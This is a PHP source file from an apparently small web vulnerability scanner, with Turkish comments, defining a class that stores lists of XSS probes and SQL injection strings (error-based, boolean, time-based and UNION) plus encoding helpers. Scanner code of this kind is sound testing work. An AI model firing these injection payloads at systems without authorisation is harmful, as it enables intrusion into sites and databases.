<?php
/**
 * Payload yönetimi sınıfı
 * XSS ve SQLi payload'larını yönetir
 */

namespace MiniWebSecScanner;

class Payloads
{
    private array $xssPayloads = [
        '<script>alert(1)</script>',
        '<img src=x onerror=alert(1)>',
        '<svg onload=alert(1)>',
        'javascript:alert(1)',
        '<iframe src="javascript:alert(1)"></iframe>',
        '<body onload=alert(1)>',
        '<input onfocus=alert(1) autofocus>',
        '<select onfocus=alert(1) autofocus>',
        '<textarea onfocus=alert(1) autofocus>',
        '<keygen onfocus=alert(1) autofocus>',
        '<video><source onerror="alert(1)">',
        '<audio src=x onerror=alert(1)>',
        '<details open ontoggle=alert(1)>'
    ];

    private array $sqliPayloads = [
        // Error-based
        "' OR '1'='1",
        "' OR 1=1--",
        "' OR 1=1#",
        "' OR 1=1/*",
        "') OR ('1'='1",
        "') OR (1=1--",
        "\" OR \"1\"=\"1",
        "\" OR 1=1--",
        "') OR ('1'='1",
        "1' OR '1'='1",
        "1' OR 1=1--",
        "1' OR 1=1#",
        
        // Boolean-based
        "' AND '1'='1",
        "' AND '1'='2",
        "1' AND '1'='1",
        "1' AND '1'='2",
        "' AND 1=1--",
        "' AND 1=2--",
        
        // Time-based (dikkatli kullanılmalı)
        "1'; WAITFOR DELAY '00:00:05'--",
        "1' AND SLEEP(5)--",
        "1' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
        
        // Union-based
        "' UNION SELECT 1,2,3--",
        "' UNION SELECT NULL,NULL,NULL--",
        "1' UNION SELECT 1,2,3--"
    ];

    /**
     * XSS payload'larını döndür
     */
    public function getXssPayloads(): array
    {
        return $this->xssPayloads;
    }

    /**
     * SQLi payload'larını döndür
     */
    public function getSqliPayloads(): array
    {
        return $this->sqliPayloads;
    }

    /**
     * Özel payload listesi oluştur
     */
    public function createCustomPayloads(string $payloadString): array
    {
        return array_map('trim', explode(',', $payloadString));
    }

    /**
     * Belirtilen tür için payload'ları döndür
     */
    public function getPayloads(string $type, ?string $customPayloads = null): array
    {
        if ($customPayloads !== null) {
            return $this->createCustomPayloads($customPayloads);
        }

        switch (strtolower($type)) {
            case 'xss':
                return $this->getXssPayloads();
            case 'sqli':
                return $this->getSqliPayloads();
            default:
                return [];
        }
    }

    /**
     * Payload'ı URL encode et
     */
    public function urlEncode(string $payload): string
    {
        return urlencode($payload);
    }

    /**
     * Payload'ı HTML entity encode et
     */
    public function htmlEncode(string $payload): string
    {
        return htmlentities($payload, ENT_QUOTES, 'UTF-8');
    }

    /**
     * Payload'ı double encode et
     */
    public function doubleEncode(string $payload): string
    {
        return urlencode(urlencode($payload));
    }
}
